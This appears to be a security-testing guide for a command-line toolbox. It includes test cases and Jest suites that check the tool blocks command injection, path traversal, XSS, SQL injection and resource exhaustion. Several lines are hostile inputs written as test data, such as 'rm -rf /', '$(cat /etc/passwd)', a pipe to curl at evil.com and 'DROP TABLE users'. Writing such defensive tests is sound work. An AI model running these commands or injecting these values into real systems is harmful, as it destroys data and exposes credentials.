# Security Testing Instructions

## Overview

This document provides comprehensive instructions for performing security testing on the Personal CLI Toolbox. These tests should be run before every release and after any security-related code changes.

## Test Categories

### 1. Input Validation Testing

#### Command Injection Testing

**Purpose**: Verify that malicious command injection attempts are blocked.

**Test Cases**:
```bash
# Test 1: Basic command chaining
pct run "test.js; rm -rf /tmp/*"
# Expected: Error - "Command injection pattern detected"

# Test 2: Command substitution
pct run "test.js $(cat /etc/passwd)"
# Expected: Error - "Command injection pattern detected"

# Test 3: Backtick execution
pct run "test.js `whoami`"
# Expected: Error - "Command injection pattern detected"

# Test 4: Pipe operations
pct run "test.js | curl http://evil.com"
# Expected: Error - "Command injection pattern detected"

# Test 5: Background execution
pct run "test.js & rm important.txt"
# Expected: Error - "Command injection pattern detected"

# Test 6: Redirection attacks
pct run "test.js > /etc/passwd"
# Expected: Error - "Command injection pattern detected"
```

**Automated Test Script**:
```typescript
// tests/security/command-injection.test.ts
import { ScriptRunner } from '../../src/cli/script-runner';

describe('Command Injection Prevention', () => {
  const scriptRunner = new ScriptRunner();
  
  const maliciousInputs = [
    'test.js; rm -rf /',
    'test.js $(cat /etc/passwd)',
    'test.js `whoami`',
    'test.js | curl http://evil.com',
    'test.js & rm important.txt',
    'test.js > /etc/passwd',
    'test.js && echo "injected"',
    'test.js || echo "fallback"',
    'test.js < /dev/null',
    'test.js 2>&1'
  ];

  maliciousInputs.forEach(input => {
    it(`should block command injection: ${input}`, () => {
      expect(() => {
        scriptRunner.execute(input);
      }).toThrow(/command injection/i);
    });
  });
});
```

#### Path Traversal Testing

**Purpose**: Verify that directory traversal attempts are blocked.

**Test Cases**:
```bash
# Test 1: Basic traversal
pct download --output "../../../etc/passwd"
# Expected: Error - "Path traversal detected"

# Test 2: Windows-style traversal
pct download --output "..\\..\\..\\windows\\system32\\config"
# Expected: Error - "Path traversal detected"

# Test 3: URL-encoded traversal
pct download --output "%2e%2e%2fetc%2fpasswd"
# Expected: Error - "Path traversal detected"

# Test 4: Double URL-encoded traversal
pct download --output "%252e%252e%252fetc%252fpasswd"
# Expected: Error - "Path traversal detected"

# Test 5: Mixed separator traversal
pct download --output "../..\\windows/system32"
# Expected: Error - "Path traversal detected"

# Test 6: Null byte injection
pct download --output "safe.txt\x00../../../etc/passwd"
# Expected: Error - "Path traversal detected"
```

**Automated Test Script**:
```typescript
// tests/security/path-traversal.test.ts
import { SecurityValidator } from '../../src/core/security/validator';

describe('Path Traversal Prevention', () => {
  const maliciousPaths = [
    '../../../etc/passwd',
    '..\\..\\..\\windows\\system32',
    '%2e%2e%2fetc%2fpasswd',
    '%252e%252e%252fetc%252fpasswd',
    '../..\\windows/system32',
    'safe.txt\x00../../../etc/passwd',
    '....//....//etc/passwd',
    '..\\..\\.\\..\\system32',
    '/var/../../../etc/passwd',
    'file.txt/../../../secrets'
  ];

  maliciousPaths.forEach(path => {
    it(`should block path traversal: ${path}`, () => {
      const result = SecurityValidator.validateFilePath(path);
      expect(result.isValid).toBe(false);
      expect(result.errors).toContain('Path traversal detected');
    });
  });
});
```

#### Input Sanitization Testing

**Purpose**: Verify that dangerous characters are properly sanitized.

**Test Cases**:
```bash
# Test 1: Special characters in query
pct music download "Song Title<script>alert('xss')</script>"
# Expected: Characters sanitized, safe query processed

# Test 2: SQL injection patterns
pct search "'; DROP TABLE users; --"
# Expected: Error - "SQL injection pattern detected"

# Test 3: Script injection
pct run --args "javascript:alert('xss')"
# Expected: Error - "Script injection pattern detected"

# Test 4: Extremely long input
pct run --args $(python -c "print('A' * 10000)")
# Expected: Error - "Input too long"

# Test 5: Control characters
pct run --args $'\x00\x01\x02\x03\x04'
# Expected: Characters sanitized or rejected
```

### 2. File System Security Testing

#### File Extension Validation

**Purpose**: Verify that only safe file extensions are allowed.

**Test Cases**:
```bash
# Test 1: Executable extensions (should be blocked)
pct download --format ".exe"
# Expected: Error - "File extension not allowed"

# Test 2: Script extensions (should be blocked for downloads)
pct download --format ".bat"
# Expected: Error - "File extension not allowed"

# Test 3: Valid audio extensions (should be allowed)
pct download --format ".mp3"
# Expected: Success

# Test 4: Case sensitivity
pct download --format ".MP3"
# Expected: Success (normalized to .mp3)

# Test 5: Multiple extensions
pct download --format ".mp3.exe"
# Expected: Error - "File extension not allowed"
```

#### Filename Sanitization Testing

**Purpose**: Verify that filenames are properly sanitized.

**Test Cases**:
```bash
# Test 1: Invalid filename characters
pct download --filename "song<>:|?*name.mp3"
# Expected: Characters replaced with safe alternatives

# Test 2: Reserved Windows names
pct download --filename "CON.mp3"
# Expected: Filename modified to avoid conflict

# Test 3: Very long filenames
pct download --filename $(python -c "print('a' * 300 + '.mp3')")
# Expected: Filename truncated to valid length

# Test 4: Hidden files (Unix)
pct download --filename ".hidden_song.mp3"
# Expected: Allowed (legitimate use case)

# Test 5: Unicode characters
pct download --filename "söng_namë.mp3"
# Expected: Handled appropriately for filesystem
```

### 3. Command Whitelist Testing

#### Allowed Commands Testing

**Purpose**: Verify that legitimate commands are allowed.

**Test Cases**:
```bash
# Test 1: Node.js execution
pct run "node --version"
# Expected: Success

# Test 2: Git commands
pct run "git status"
# Expected: Success

# Test 3: Python execution
pct run "python3 --version"
# Expected: Success

# Test 4: NPM commands
pct run "npm list"
# Expected: Success

# Test 5: System utilities
pct run "ls -la" # Unix
pct run "dir" # Windows
# Expected: Success
```

#### Blocked Commands Testing

**Purpose**: Verify that dangerous commands are blocked.

**Test Cases**:
```bash
# Test 1: System administration
pct run "sudo rm -rf /"
# Expected: Error - "Command not allowed"

# Test 2: Network attacks
pct run "nmap -sS target.com"
# Expected: Error - "Command not allowed"

# Test 3: Process manipulation
pct run "kill -9 1"
# Expected: Error - "Command not allowed"

# Test 4: File system manipulation
pct run "chmod 777 /etc/passwd"
# Expected: Error - "Command not allowed"

# Test 5: Package installation
pct run "apt-get install malware"
# Expected: Error - "Command not allowed"
```

### 4. Dependency Security Testing

#### Vulnerability Scanning

**Purpose**: Verify that no known vulnerabilities exist in dependencies.

**Manual Testing**:
```bash
# Run npm audit
npm audit

# Expected output: "found 0 vulnerabilities"
# If vulnerabilities found, review and update dependencies

# Check for outdated packages
npm outdated

# Update dependencies if needed
npm update

# Re-run audit after updates
npm audit
```

**Automated Dependency Testing**:
```typescript
// tests/security/dependency-security.test.ts
import { execSync } from 'child_process';

describe('Dependency Security', () => {
  it('should have no known vulnerabilities', () => {
    const auditResult = execSync('npm audit --json', { encoding: 'utf8' });
    const audit = JSON.parse(auditResult);
    
    expect(audit.metadata.vulnerabilities.total).toBe(0);
  });

  it('should use secure versions of critical packages', () => {
    const packageJson = require('../../package.json');
    
    // Check specific secure versions
    expect(packageJson.overrides['form-data']).toMatch(/^\^4\./);
    expect(packageJson.overrides['tough-cookie']).toMatch(/^\^4\.1\./);
    expect(packageJson.overrides['xml2js']).toMatch(/^\^0\.6\./);
  });
});
```

### 5. Error Handling Security Testing

#### Information Disclosure Prevention

**Purpose**: Verify that error messages don't expose sensitive information.

**Test Cases**:
```bash
# Test 1: Invalid file access
pct read "/etc/shadow"
# Expected: Generic error, no file contents exposed

# Test 2: Database errors (if applicable)
pct query "SELECT * FROM nonexistent_table"
# Expected: Generic database error, no schema exposed

# Test 3: Network errors
pct download "http://nonexistent-domain.fake/file.mp3"
# Expected: Network error without internal details

# Test 4: Permission errors
pct write "/root/restricted_file.txt"
# Expected: Permission error without system details

# Test 5: Stack trace exposure
pct run "undefined_function()"
# Expected: User-friendly error without stack trace
```

### 6. Performance and Resource Security Testing

#### Resource Exhaustion Testing

**Purpose**: Verify protection against resource exhaustion attacks.

**Test Cases**:
```bash
# Test 1: Large input handling
echo $(python -c "print('A' * 1000000)") | pct process
# Expected: Input rejected with size limit error

# Test 2: Memory exhaustion
pct run "node -e 'const arr = []; while(true) arr.push(new Array(1000000))'"
# Expected: Process terminated or limited

# Test 3: CPU exhaustion
pct run "node -e 'while(true) {}'"
# Expected: Process terminated after timeout

# Test 4: Disk space exhaustion
pct download --output "/tmp/huge_file" "http://example.com/10gb_file.zip"
# Expected: Download cancelled if exceeding limits

# Test 5: Network exhaustion
for i in {1..1000}; do pct download "http://example.com/file$i.mp3" &; done
# Expected: Rate limiting or connection limiting
```

## Test Execution Procedures

### Pre-Commit Testing

Before committing any code changes:

1. **Run Unit Tests**:
   ```bash
   npm test
   ```

2. **Run Security Tests**:
   ```bash
   npm run test:security
   ```

3. **Run Linting**:
   ```bash
   npm run lint
   ```

4. **Manual Security Spot Checks**:
   - Test one command injection scenario
   - Test one path traversal scenario
   - Verify error messages don't expose sensitive data

### Pre-Release Testing

Before releasing a new version:

1. **Full Security Test Suite**:
   ```bash
   npm run test:security:full
   ```

2. **Dependency Audit**:
   ```bash
   npm audit
   npm outdated
   ```

3. **Manual Security Testing**:
   - Execute all test cases from each category
   - Test with malicious payloads from security frameworks
   - Verify all security documentation is up to date

4. **Performance Security Testing**:
   ```bash
   npm run test:performance:security
   ```

### Continuous Integration Testing

Automated tests that should run on every commit:

```yaml
# .github/workflows/security.yml
name: Security Tests

on: [push, pull_request]

jobs:
  security:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v2
      - uses: actions/setup-node@v2
        with:
          node-version: '16'
      
      - name: Install dependencies
        run: npm ci
      
      - name: Run security tests
        run: npm run test:security
      
      - name: Run dependency audit
        run: npm audit
      
      - name: Run static security analysis
        run: npm run security:scan
```

## Test Environment Setup

### Local Testing Environment

1. **Isolated Testing Directory**:
   ```bash
   mkdir ~/security-test-env
   cd ~/security-test-env
   git clone https://github.com/jordolang/personal-cli-toolbox.git
   cd personal-cli-toolbox
   ```

2. **Test Data Setup**:
   ```bash
   # Create test files and directories
   mkdir test-files
   echo "safe content" > test-files/safe.txt
   echo "sensitive data" > test-files/sensitive.txt
   chmod 600 test-files/sensitive.txt
   ```

3. **Container Testing**:
   ```bash
   # Test in isolated container
   docker run -it --rm -v $(pwd):/app node:16 bash
   cd /app
   npm install
   npm test
   ```

### Security Testing Tools

#### Static Analysis Tools

1. **ESLint Security Plugin**:
   ```bash
   npm install --save-dev eslint-plugin-security
   ```

2. **Node Security Platform**:
   ```bash
   npm audit
   ```

3. **Semgrep**:
   ```bash
   pip install semgrep
   semgrep --config=auto .
   ```

#### Dynamic Analysis Tools

1. **Custom Security Test Runner**:
   ```typescript
   // tools/security-test-runner.ts
   import { SecurityValidator } from '../src/core/security/validator';
   
   export class SecurityTestRunner {
     static runMaliciousInputTest(inputs: string[]): TestResult[] {
       return inputs.map(input => {
         const result = SecurityValidator.validateInput(input);
         return {
           input,
           blocked: !result.isValid,
           errors: result.errors
         };
       });
     }
   }
   ```

2. **Fuzzing Framework**:
   ```typescript
   // tools/fuzzer.ts
   export class SecurityFuzzer {
     static generateMaliciousInputs(): string[] {
       return [
         ...this.generateCommandInjectionPayloads(),
         ...this.generatePathTraversalPayloads(),
         ...this.generateScriptInjectionPayloads(),
         ...this.generateSQLInjectionPayloads()
       ];
     }
   }
   ```

## Test Documentation and Reporting

### Test Results Documentation

Create detailed reports for each test run:

```typescript
// Example test report
{
  "testRun": {
    "timestamp": "2024-12-02T10:30:00Z",
    "version": "1.2.3",
    "environment": "staging",
    "results": {
      "commandInjection": {
        "total": 50,
        "passed": 50,
        "failed": 0,
        "details": [...]
      },
      "pathTraversal": {
        "total": 30,
        "passed": 30,
        "failed": 0,
        "details": [...]
      }
    }
  }
}
```

### Security Test Metrics

Track security testing metrics over time:

- **Test Coverage**: Percentage of security scenarios covered
- **False Positive Rate**: Rate of legitimate inputs incorrectly blocked
- **False Negative Rate**: Rate of malicious inputs incorrectly allowed
- **Performance Impact**: Overhead introduced by security checks

### Incident Response Testing

Periodically test incident response procedures:

1. **Simulated Security Breach**:
   - Inject a simulated vulnerability
   - Test detection and response procedures
   - Verify documentation and communication processes

2. **Recovery Testing**:
   - Test backup and recovery procedures
   - Verify system can be restored after compromise
   - Test monitoring and alerting systems

---

**Document Version**: 1.0  
**Last Updated**: December 2024  
**Next Review**: March 2025
